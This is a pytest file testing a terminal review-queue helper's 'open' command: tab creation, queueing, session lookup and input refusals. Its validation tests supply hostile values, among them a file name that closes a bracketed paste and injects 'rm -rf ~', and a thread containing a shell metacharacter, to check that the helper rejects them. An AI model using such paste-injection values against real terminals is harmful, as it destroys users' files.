"""Sociable tests of the helper's coordinators: open, end, edit, through main.

main(argv, env, terminal, helper_command, out, err, now=None, vim=None, project=None) -> exit code.
project is a no-argument callable returning the absolute path of the main checkout of the
helper's working directory (the parent of git's common dir), or None outside a git
repository; these tests pass a stub. The project's name is the last part of that path.
now is a callable returning an aware UTC datetime; these tests pass a fixed one. argv has no
program name. The Terminal port is a scripted fake: it answers only what a
test scripted and fails the test on any other call. So is vim, the injected
`vim(argv, env) -> bool` that `edit` runs: each call runs the next scripted
step, which may change state the way vim's own `end` call would (by calling
the helper's end through main), return True for "the tab was hung up", or be an
OSError raised because vim cannot run. The state directory and
the files are real (tmp_path), since they are not collaborators.

The state of a run is one Outcome: exit code, stdout, stderr, the terminal
calls, the vim calls (argv and the REVIEW_* variables), the item.json of every
item in the queue, and the files under
<state>/unsent/ (None while that directory does not exist). Item ids are not
predictable, so the observer shows an id equal to its directory name as
"<id>", and a directory under the queue in an argv as "<item>".

Terminal and vim calls are read back from the fakes. Reason: the coordinator's
effects on the terminal (open a tab, paste notes) and on vim (which file, which
environment) leave no return value, and the effects are what the story is about.

Item files follow the design: queue key dir = <state root>/<queue key
of the main checkout's path>, item dir inside it, item.json {id, file, thread,
project (the name), session, session_name, block, state, abort_sent, seq},
notes.md beside it. The queue key is written out as a literal below. Items are ordered by seq, never by the
directory name: the ids below are chosen so the two orders differ.
"""

import fcntl
import io
import json
from dataclasses import dataclass, field, replace
from datetime import UTC, datetime
from pathlib import Path

import pytest

from rex_review.fake_terminal import FakeTerminal
from rex_review.scripts import VIM_SCRIPT_PATH

THREAD = "wf-X: Rex review"
PROJECT = "proj-x"
PROJECT_PATH = "/w/proj-x"
QUEUE_KEYS = {
    "/w/proj-x": "_w_proj-x-9e8d898c",
    "/w/proj-y": "_w_proj-y-78a0d059",
    "/w/other": "_w_other-733f07a1",
    "/w/skills--private": "_w_skills--private-882e123f",
}
PYTHON = "/interpreters/python3"
HELPER_PATH = "/plugins/rex-review/scripts/review"
HELPER = [PYTHON, HELPER_PATH]
USAGE = "usage: review open <file> --thread <text>"
ABORT = f"# {THREAD}\nreview: aborted, no notes"
ITEM_ID = "i1"
NOW = datetime(2026, 11, 23, 9, 5, 7, tzinfo=UTC)
STAMP = "20261123T090507Z"
TOKEN = "0123456789abcdef0123456789abcdef"
TOKEN_HASH = "3eb1bd439947eb762998e566ccc2e099c791118b2f40579cc4f7da2b5061b7f9"
WRONG_TOKEN = "fedcba9876543210fedcba9876543210"
NOT_THIS_TAB = "review: not this queue's review tab\n"
WHOAMI_CALL = ("whoami",)
NO_SESSION = (
    "review: not inside Rex (REX_SESSION is unset and rex whoami gave no session_id);"
    " run this session in a Rex pane,"
    " or set REX_SESSION and REX_BLOCK from rex whoami --json run in that pane"
)
NO_BLOCK = (
    "review: not inside Rex (REX_BLOCK is unset and rex whoami gave no block_id);"
    " run this session in a Rex pane,"
    " or set REX_SESSION and REX_BLOCK from rex whoami --json run in that pane"
)


class ScriptedTerminal:
    """Answers only what the test scripted; any other call fails the test."""

    def __init__(self, **scripted):
        self.scripted = scripted
        self.calls = []

    def _answer(self, call):
        self.calls.append(call)
        if call[0] not in self.scripted:
            raise AssertionError(f"unscripted terminal call: {call}")
        answer = self.scripted[call[0]]
        if isinstance(answer, list):
            answer = answer.pop(0)
        if isinstance(answer, Exception):
            raise answer
        return answer

    def whoami(self):
        return self._answer(("whoami",))

    def open_review_tab(self, session, label, argv):
        return self._answer(("open_review_tab", session, label, list(argv)))

    def find_review_tab(self, project):
        return self._answer(("find_review_tab", project))

    def session_name(self, session):
        return self._answer(("session_name", session))

    def send_notes_to_asker(self, session, block, text):
        return self._answer(("send_notes_to_asker", session, block, text))

    def place_tab_after_asker(self, session, block, tab_id):
        return self._answer(("place_tab_after_asker", session, block, tab_id))

    def label_tab(self, session, tab_id, label):
        return self._answer(("label_tab", session, tab_id, label))

    def show_pane(self, session, block):
        return self._answer(("show_pane", session, block))

    def pane_exists(self, session, block):
        return self._answer(("pane_exists", session, block))

    def active_pane(self, session):
        return self._answer(("active_pane", session))

    def tab_pane(self, session, tab_id):
        return self._answer(("tab_pane", session, tab_id))

    def waiting_marker(self, thread):
        return self._answer(("waiting_marker", thread))

    def clear_marker(self):
        return self._answer(("clear_marker",))


class ScriptedVim:
    """Runs the next scripted step on each call; any call beyond them fails the test.

    A step is a callable returning True when the tab was hung up, or an
    exception to raise.
    """

    def __init__(self, *steps):
        self.steps = list(steps)
        self.calls = []

    def __call__(self, argv, env):
        self.calls.append(
            (list(argv), {k: v for k, v in env.items() if k.startswith("REVIEW_")})
        )
        if not self.steps:
            raise AssertionError(f"unscripted vim call: {argv}")
        step = self.steps.pop(0)
        if isinstance(step, Exception):
            raise step
        return step()


@dataclass(frozen=True)
class Outcome:
    exit_code: int
    stdout: str
    stderr: str
    terminal_calls: list = field(default_factory=list)
    vim_calls: list = field(default_factory=list)
    items: list = field(default_factory=list)
    unsent: object = None


def outcome(**overrides):
    clean = Outcome(
        exit_code=0,
        stdout="",
        stderr="",
        terminal_calls=[],
        vim_calls=[],
        items=[],
        unsent=None,
    )
    return replace(clean, **overrides)


def item(**overrides):
    return {
        "id": "<id>",
        "file": "/work/plan.md",
        "thread": THREAD,
        "project": PROJECT,
        "session": "S1",
        "session_name": "planning",
        "block": "B1",
        "state": "open",
        "abort_sent": False,
        "seq": 1,
        **overrides,
    }


def open_call(label="review: proj-x (1) from planning"):
    return ("open_review_tab", "S1", label, [*HELPER, "edit", "<item>", TOKEN])


OPEN_CALL = open_call()
FIND_CALL = ("find_review_tab", "proj-x")
ACTIVE_CALL = ("active_pane", "S1")
SESSION_NAME_CALL = ("session_name", "S1")


ELSEWHERE = {"active_pane": "O1", "tab_pane": "TP3"}
END_ELSEWHERE_CALLS = [ACTIVE_CALL, ("tab_pane", "S1", "w3")]


def found_tab(helper, tab_id="w3", session="S1"):
    """The tab find_review_tab answers with; its label is not read by the helper."""
    return helper.Tab(id=tab_id, label="review: proj-x (1)", session=session)


def label_call(label, tab_id="w3", session="S1"):
    return ("label_tab", session, tab_id, label)


def place_call(block="B1", tab_id="w9"):
    return ("place_tab_after_asker", "S1", block, tab_id)


def send_call(text, block="B1", session="S1"):
    return ("send_notes_to_asker", session, block, text)


def new_item(root, **overrides):
    return item(**{"file": str(root / "plan.md"), **overrides})


def first(root, **overrides):
    """a.md's review, queued by pane B7: the one the human is in."""
    return item(
        **{
            "thread": "wf-A: first",
            "file": str(root / "plan.md"),
            "block": "B7",
            **overrides,
        }
    )


def second(root, **overrides):
    """b.md's review, queued by pane B8 after the first and still waiting."""
    return item(
        **{
            "thread": "wf-B: second",
            "file": str(root / "b.md"),
            "block": "B8",
            "state": "queued",
            "seq": 2,
            **overrides,
        }
    )


def third(root, **overrides):
    """c.md's review, queued by pane B9 after the second and still waiting."""
    return second(
        root,
        **{
            "thread": "wf-C: third",
            "file": str(root / "c.md"),
            "block": "B9",
            "seq": 3,
            **overrides,
        },
    )


def queued_now(root, **overrides):
    """What `review open b.md --thread "wf-B: second"` from pane B1 stores when it must wait."""
    return new_item(
        root,
        **{
            "file": str(root / "b.md"),
            "thread": "wf-B: second",
            "state": "queued",
            "seq": 2,
            **overrides,
        },
    )


FIRST_NOTES = "# wf-A: first\nT1\n"
SECOND_NOTES = "# wf-B: second\nT2\n"
THIRD_NOTES = "# wf-C: third\nT3\n"
FIRST_ABORT = "# wf-A: first\nreview: aborted, no notes"


def opened(root, **overrides):
    """The happy path of `review open plan.md --thread <THREAD>`."""
    return outcome(
        **{
            "stdout": f"review: opened {THREAD}\n",
            "terminal_calls": [
                SESSION_NAME_CALL,
                FIND_CALL,
                OPEN_CALL,
                place_call(),
                ACTIVE_CALL,
            ],
            "items": [new_item(root)],
            **overrides,
        }
    )


def refused(stderr, code, **overrides):
    return outcome(**{"exit_code": code, "stderr": stderr, **overrides})


def stub_path(tmp_path, *names):
    """A PATH of one directory holding an executable stub for each name."""
    directory = tmp_path / ("editors-" + "-".join(names))
    directory.mkdir(exist_ok=True)
    for name in names:
        stub = directory / name
        stub.write_text("#!/bin/sh\n")
        stub.chmod(0o755)
    return str(directory)


def environment(tmp_path, **overrides):
    env = {
        "PATH": stub_path(tmp_path, "vim"),
        "REX_SESSION": "S1",
        "REX_BLOCK": "B1",
        "REVIEW_TOKEN": TOKEN,
        STATE_ROOT_KEY: str(tmp_path / "state" / "rex-review"),
        **overrides,
    }
    return {k: v for k, v in env.items() if v is not None}


STATE_ROOT_KEY = "STATE_ROOT_FOR_TEST"


def state_root_of(env):
    """The root these tests pass to main(root=...); the key is the tests' own, the helper ignores it."""
    return Path(env[STATE_ROOT_KEY])


def unsent_dir(env):
    return state_root_of(env) / "unsent"


def saved_message(env, name, block="B1"):
    return (
        f"review: could not send to pane {block}; "
        f"notes saved to {unsent_dir(env) / name}. Enter to close.\n"
    )


def store_unsent(env, name, content):
    """A file an earlier failed send left under <state>/unsent/."""
    unsent_dir(env).mkdir(parents=True, exist_ok=True)
    (unsent_dir(env) / name).write_text(content)


def queue_dir(env, project=PROJECT_PATH):
    return state_root_of(env) / QUEUE_KEYS[project]


def tab_file(env, project=PROJECT_PATH):
    """Where the hash of the queue's review tab token lives, beside the queue."""
    return state_root_of(env) / f"{QUEUE_KEYS[project]}.tab"


def store(env, stored, notes=None, item_id=ITEM_ID):
    """Write an item as an earlier command left it, under the id i1 unless told.

    The queue's review tab, as the helper opened it, carries TOKEN.
    """
    directory = queue_dir(env) / item_id
    directory.mkdir(parents=True)
    tab_file(env).write_text(TOKEN_HASH)
    (directory / "item.json").write_text(json.dumps({**stored, "id": item_id}))
    if notes is not None:
        (directory / "notes.md").write_text(notes)
    return directory


@pytest.fixture
def workdir(tmp_path, monkeypatch):
    root = tmp_path.resolve()
    (root / "plan.md").write_text("plan\n")
    (root / "b.md").write_text("b\n")
    (root / "c.md").write_text("c\n")
    (root / "d.md").write_text("d\n")
    (root / "b2.md").write_text("b2\n")
    (root / "somedir").mkdir()
    monkeypatch.chdir(root)
    return root


def observe(code, out, err, terminal, env, vim=None, project=PROJECT_PATH):
    queue = queue_dir(env, project)
    directories = sorted(queue.iterdir()) if queue.exists() else []
    items = []
    for directory in directories:
        data = json.loads((directory / "item.json").read_text())
        items.append(
            {**data, "id": "<id>" if data["id"] == directory.name else data["id"]}
        )
    calls = []
    for call in terminal.calls:
        if call[0] == "open_review_tab":
            argv = ["<item>" if Path(p).parent == queue else p for p in call[3]]
            call = call[:3] + (argv,)
        calls.append(call)
    saved = unsent_dir(env)
    return Outcome(
        exit_code=code,
        stdout=out.getvalue(),
        stderr=err.getvalue(),
        terminal_calls=calls,
        vim_calls=vim.calls if vim else [],
        items=sorted(items, key=lambda i: i["thread"]),
        unsent=(
            {f.name: f.read_text() for f in sorted(saved.iterdir())}
            if saved.exists()
            else None
        ),
    )


def run(helper, argv, env, terminal, vim=None, project=PROJECT_PATH):
    out, err = io.StringIO(), io.StringIO()
    injected = {"vim": vim} if vim else {}
    code = helper.main(
        argv,
        env,
        terminal,
        HELPER,
        out,
        err,
        now=lambda: NOW,
        project=lambda: project,
        root=state_root_of(env),
        new_token=lambda: TOKEN,
        **injected,
    )
    return observe(code, out, err, terminal, env, vim, project or PROJECT_PATH)


def open_argv(file="plan.md", thread=THREAD):
    return ["open", file, "--thread", thread]


def end_argv(env, outcome_word):
    return ["end", str(queue_dir(env) / ITEM_ID), outcome_word]


def test_open_creates_the_item_the_tab_and_reports_it(helper, tmp_path, workdir):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(workdir)


def test_open_places_the_new_tab_after_the_tab_of_the_pane_that_asked(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_BLOCK="B4")
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w12",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(block="B4", tab_id="w12"),
            ACTIVE_CALL,
        ],
        items=[new_item(workdir, block="B4")],
    )


def test_open_keeps_the_tab_and_the_item_and_says_so_when_the_tab_cannot_be_placed(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=helper.TerminalError("boom"),
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir, stderr="review: could not place the review tab: boom\n"
    )


def test_a_request_that_queues_behind_an_open_tab_places_nothing(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_BLOCK="B3")
    store(env, first(workdir))
    terminal = ScriptedTerminal(
        session_name="planning", find_review_tab=found_tab(helper), label_tab=None
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
        ],
        items=[first(workdir), queued_now(workdir, block="B3")],
    )


def test_a_tab_recreated_after_a_hand_close_is_placed_for_the_pane_that_asked_not_the_promoted_items(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_BLOCK="B3")
    store(env, second(workdir, seq=1))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
    )

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-C: third (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            open_call("review: proj-x (2) from planning"),
            place_call(block="B3"),
        ],
        items=[
            second(workdir, seq=1, state="open"),
            queued_now(
                workdir,
                file=str(workdir / "c.md"),
                thread="wf-C: third",
                seq=2,
                block="B3",
            ),
        ],
    )


def test_open_stores_the_absolute_path_of_a_relative_file(helper, tmp_path, workdir):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md"), env, terminal)

    assert got == opened(workdir, items=[new_item(workdir, file=str(workdir / "b.md"))])


def test_another_project_gets_its_own_tab_in_the_requesters_session_with_its_own_queue(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal, project="/w/other")
    first_project_item_after = json.loads(
        (queue_dir(env) / ITEM_ID / "item.json").read_text()
    )

    assert (got, first_project_item_after) == (
        opened(
            workdir,
            terminal_calls=[
                SESSION_NAME_CALL,
                ("find_review_tab", "other"),
                open_call("review: other (1) from planning"),
                place_call(),
                ACTIVE_CALL,
            ],
            items=[new_item(workdir, project="other")],
        ),
        {**first(workdir), "id": ITEM_ID},
    )


def whoami_gives(session_id, block_id):
    return {"session_id": session_id, "block_id": block_id}


def outside_rex_env(tmp_path, **overrides):
    return environment(tmp_path, REX_SESSION=None, REX_BLOCK=None, **overrides)


def test_open_finds_its_session_and_pane_from_rex_whoami_when_neither_variable_is_set(
    helper, tmp_path, workdir
):
    env = outside_rex_env(tmp_path)
    terminal = ScriptedTerminal(
        whoami=whoami_gives("S1", "B1"),
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        terminal_calls=[
            WHOAMI_CALL,
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
    )


def test_a_set_block_variable_wins_over_the_block_rex_whoami_gives(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_SESSION=None, REX_BLOCK="B2")
    terminal = ScriptedTerminal(
        whoami=whoami_gives("S1", "B1"),
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        terminal_calls=[
            WHOAMI_CALL,
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(block="B2"),
            ACTIVE_CALL,
        ],
        items=[new_item(workdir, block="B2")],
    )


def test_a_set_session_variable_wins_over_the_session_rex_whoami_gives(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_SESSION="S2", REX_BLOCK=None)
    terminal = ScriptedTerminal(
        whoami=whoami_gives("S1", "B1"),
        session_name="build",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        terminal_calls=[
            WHOAMI_CALL,
            ("session_name", "S2"),
            FIND_CALL,
            (
                "open_review_tab",
                "S2",
                "review: proj-x (1) from build",
                [*HELPER, "edit", "<item>", TOKEN],
            ),
            ("place_tab_after_asker", "S2", "B1", "w9"),
            ("active_pane", "S2"),
        ],
        items=[new_item(workdir, session="S2", session_name="build")],
    )


@pytest.mark.parametrize(
    "env_overrides, answer, stderr",
    [
        pytest.param(
            {"REX_SESSION": None},
            whoami_gives(None, "B1"),
            NO_SESSION,
            id="a_session_variable_unset_and_whoami_gives_no_session_id",
        ),
        pytest.param(
            {"REX_BLOCK": None},
            whoami_gives("S1", None),
            NO_BLOCK,
            id="a_block_variable_unset_and_whoami_gives_no_block_id",
        ),
        pytest.param(
            {"REX_SESSION": None, "REX_BLOCK": None},
            whoami_gives(None, None),
            NO_SESSION,
            id="both_unset_and_whoami_gives_neither_reports_the_session_first",
        ),
    ],
)
def test_open_refuses_when_a_variable_is_unset_and_rex_whoami_does_not_give_the_field(
    helper, tmp_path, workdir, env_overrides, answer, stderr
):
    env = environment(tmp_path, **env_overrides)
    terminal = ScriptedTerminal(whoami=answer)

    got = run(helper, open_argv(), env, terminal)

    assert got == refused(stderr + "\n", 1, terminal_calls=[WHOAMI_CALL])


@pytest.mark.parametrize(
    "env_overrides, stderr",
    [
        pytest.param({"REX_SESSION": None}, NO_SESSION, id="a_session_variable_unset"),
        pytest.param({"REX_BLOCK": None}, NO_BLOCK, id="a_block_variable_unset"),
        pytest.param(
            {"REX_SESSION": None, "REX_BLOCK": None},
            NO_SESSION,
            id="both_unset_reports_the_session_first",
        ),
    ],
)
def test_open_refuses_when_rex_whoami_fails_and_a_variable_is_unset(
    helper, tmp_path, workdir, env_overrides, stderr
):
    env = environment(tmp_path, **env_overrides)
    terminal = ScriptedTerminal(
        whoami=helper.TerminalError("rex whoami failed: exit 1")
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == refused(stderr + "\n", 1, terminal_calls=[WHOAMI_CALL])


@pytest.mark.parametrize(
    "argv, project",
    [
        pytest.param(open_argv(), None, id="before_the_git_check"),
        pytest.param(
            open_argv(file="nope.md"), PROJECT_PATH, id="before_a_missing_file"
        ),
    ],
)
def test_open_reports_a_session_it_cannot_find_before_the_git_check_and_the_file(
    helper, tmp_path, workdir, argv, project
):
    env = environment(tmp_path, REX_SESSION=None)
    terminal = ScriptedTerminal(
        whoami=helper.TerminalError("rex whoami failed: exit 1")
    )

    got = run(helper, argv, env, terminal, project=project)

    assert got == refused(NO_SESSION + "\n", 1, terminal_calls=[WHOAMI_CALL])


def test_open_outside_a_git_repository_refuses_and_takes_no_terminal_action(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal()

    got = run(helper, open_argv(), env, terminal, project=None)

    assert got == refused("review: not in a git repository\n", 2)


@pytest.mark.parametrize(
    "argv, env_overrides, stderr, code",
    [
        pytest.param(
            open_argv(file="nope.md"),
            {},
            "review: no such file: nope.md\n",
            2,
            id="a_missing_file_is_reported_before_the_git_check",
        ),
        pytest.param(
            open_argv(thread=""),
            {},
            USAGE + "\n",
            2,
            id="a_bad_thread_is_reported_before_the_git_check",
        ),
    ],
)
def test_open_outside_a_git_repository_gives_an_earlier_refusal_first(
    helper, tmp_path, workdir, argv, env_overrides, stderr, code
):
    env = environment(tmp_path, **env_overrides)
    terminal = ScriptedTerminal()

    got = run(helper, argv, env, terminal, project=None)

    assert got == refused(stderr, code)


def test_a_request_from_another_session_queues_behind_the_tab_and_labels_it_with_the_session_of_the_open_review(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_SESSION="S2", REX_BLOCK="Q")
    store(env, first(workdir, session="S1", session_name="planning"))
    terminal = ScriptedTerminal(
        session_name="build",
        find_review_tab=found_tab(helper, session="S1"),
        label_tab=None,
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (2 in queue)\n",
        terminal_calls=[
            ("session_name", "S2"),
            FIND_CALL,
            label_call("review: proj-x (2) from planning", session="S1"),
        ],
        items=[
            first(workdir, session="S1", session_name="planning"),
            queued_now(workdir, block="Q", session="S2", session_name="build"),
        ],
    )


def test_a_request_queued_behind_a_tab_with_no_open_review_labels_it_without_a_session(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir, state="submitted"))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=found_tab(helper),
        label_tab=None,
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (1 in queue)\n",
        terminal_calls=[SESSION_NAME_CALL, FIND_CALL, label_call("review: proj-x (1)")],
        items=[first(workdir, state="submitted"), queued_now(workdir)],
    )


def test_a_request_still_queues_and_warns_when_the_tab_cannot_be_labeled(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=found_tab(helper),
        label_tab=helper.TerminalError("boom"),
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (2 in queue)\n",
        stderr="review: could not label the review tab: boom\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
        ],
        items=[first(workdir), queued_now(workdir)],
    )


def test_a_tab_closed_by_hand_is_replaced_with_a_label_for_the_session_of_the_promoted_review(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, second(workdir, seq=1, session="S2", session_name="build"))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
    )

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-C: third (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            open_call("review: proj-x (2) from build"),
            place_call(),
        ],
        items=[
            second(workdir, seq=1, state="open", session="S2", session_name="build"),
            queued_now(
                workdir, file=str(workdir / "c.md"), thread="wf-C: third", seq=2
            ),
        ],
    )


@pytest.mark.parametrize(
    "argv, env_overrides, stderr, code",
    [
        pytest.param(
            open_argv(file="nope.md"),
            {},
            "review: no such file: nope.md\n",
            2,
            id="a_missing_file_is_refused_as_given",
        ),
        pytest.param(
            open_argv(file="nope.md", thread=""),
            {},
            "review: no such file: nope.md\n",
            2,
            id="a_missing_file_is_reported_before_a_bad_thread",
        ),
        pytest.param(
            open_argv(file="somedir"),
            {},
            "review: cannot read somedir\n",
            2,
            id="a_directory_cannot_be_read",
        ),
        pytest.param(
            ["open", "plan.md"],
            {},
            USAGE + "\n",
            2,
            id="a_missing_thread_option_is_the_usage_line",
        ),
        pytest.param(
            ["open", "plan.md", "--thread"],
            {},
            USAGE + "\n",
            2,
            id="a_thread_option_without_a_value_is_the_usage_line",
        ),
        pytest.param(
            open_argv(thread=""),
            {},
            USAGE + "\n",
            2,
            id="an_empty_thread_is_the_usage_line",
        ),
        pytest.param(
            open_argv(thread="a\nb"),
            {},
            USAGE + "\n",
            2,
            id="a_thread_with_a_newline_is_the_usage_line",
        ),
        pytest.param(
            open_argv(thread="a\rb"),
            {},
            USAGE + "\n",
            2,
            id="a_thread_with_a_carriage_return_is_the_usage_line",
        ),
        pytest.param(
            open_argv(thread="a\x1bb"),
            {},
            USAGE + "\n",
            2,
            id="a_thread_with_escape_is_the_usage_line",
        ),
        pytest.param(
            open_argv(thread="a\x1b[201~b"),
            {},
            USAGE + "\n",
            2,
            id="a_thread_that_closes_the_paste_is_the_usage_line",
        ),
        pytest.param(
            open_argv(thread="a; cmd"),
            {},
            USAGE + "\n",
            2,
            id="a_thread_with_a_shell_metacharacter_is_the_usage_line",
        ),
        pytest.param(
            ["open", "--thread", THREAD],
            {},
            USAGE + "\n",
            2,
            id="a_missing_file_argument_is_the_usage_line",
        ),
        pytest.param(
            open_argv() + ["--bogus"],
            {},
            USAGE + "\n",
            2,
            id="an_unknown_option_is_the_usage_line",
        ),
    ],
)
def test_open_refuses_before_any_terminal_action_and_prints_nothing_on_stdout(
    helper, tmp_path, workdir, argv, env_overrides, stderr, code
):
    env = environment(tmp_path, **env_overrides)
    terminal = ScriptedTerminal()

    got = run(helper, argv, env, terminal)

    assert got == refused(stderr, code)


CONTROL_NAMES = [
    pytest.param("x\x1b[201~\nrm -rf ~\n.md", id="a_paste_closing_escape_and_newlines"),
    pytest.param("x\ny.md", id="a_newline"),
    pytest.param("x\ty.md", id="a_tab"),
    pytest.param("x\x7fy.md", id="a_delete"),
]


@pytest.mark.parametrize("name", CONTROL_NAMES)
def test_open_refuses_an_existing_file_whose_path_has_a_control_character(
    helper, tmp_path, workdir, name
):
    (workdir / name).write_text("hostile\n")
    env = environment(tmp_path)
    terminal = ScriptedTerminal()

    got = run(helper, open_argv(file=name), env, terminal)

    assert got == refused(USAGE + "\n", 2)


def test_a_second_request_waits_while_a_review_tab_is_open(helper, tmp_path, workdir):
    env = environment(tmp_path)
    store(env, first(workdir))
    terminal = ScriptedTerminal(
        session_name="planning", find_review_tab=found_tab(helper), label_tab=None
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
        ],
        items=[first(workdir), queued_now(workdir)],
    )


def test_a_third_request_counts_the_open_review_and_both_waiting(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir))
    store(env, second(workdir), item_id="i2")
    terminal = ScriptedTerminal(
        session_name="planning", find_review_tab=found_tab(helper), label_tab=None
    )

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-C: third (3 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            label_call("review: proj-x (3) from planning"),
        ],
        items=[
            first(workdir),
            second(workdir),
            queued_now(
                workdir, file=str(workdir / "c.md"), thread="wf-C: third", seq=3
            ),
        ],
    )


def test_a_request_queues_when_a_tab_is_found_but_no_item_is_open(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir, state="submitted"))
    terminal = ScriptedTerminal(
        session_name="planning", find_review_tab=found_tab(helper), label_tab=None
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (1 in queue)\n",
        terminal_calls=[SESSION_NAME_CALL, FIND_CALL, label_call("review: proj-x (1)")],
        items=[first(workdir, state="submitted"), queued_now(workdir)],
    )


def test_a_tab_closed_by_hand_opens_the_first_waiting_item_in_a_new_tab_and_queues_the_new_one(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir))
    store(env, second(workdir), item_id="i3")
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        send_notes_to_asker=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
    )

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-C: third (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            send_call(FIRST_ABORT, block="B7"),
            open_call("review: proj-x (2) from planning"),
            place_call(),
        ],
        items=[
            first(workdir, state="aborted", abort_sent=True),
            second(workdir, state="open"),
            queued_now(
                workdir, file=str(workdir / "c.md"), thread="wf-C: third", seq=3
            ),
        ],
    )


def test_open_refuses_a_queue_it_cannot_read_after_asking_only_for_the_session_name(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(state="sleeping"))
    terminal = ScriptedTerminal(session_name="planning")

    got = run(helper, open_argv(), env, terminal)

    assert got == refused(
        f"review: cannot read queue {queue_dir(env)}\n",
        2,
        terminal_calls=[SESSION_NAME_CALL],
        items=[item(state="sleeping")],
    )


def test_open_writes_nothing_when_the_session_name_cannot_be_fetched(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(session_name=helper.TerminalError("boom"))

    got = run(helper, open_argv(), env, terminal)

    assert got == refused(
        "review: boom\n", 1, terminal_calls=[SESSION_NAME_CALL], items=[]
    )


def test_open_takes_no_lock_when_the_session_name_cannot_be_fetched(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(session_name=helper.TerminalError("boom"))

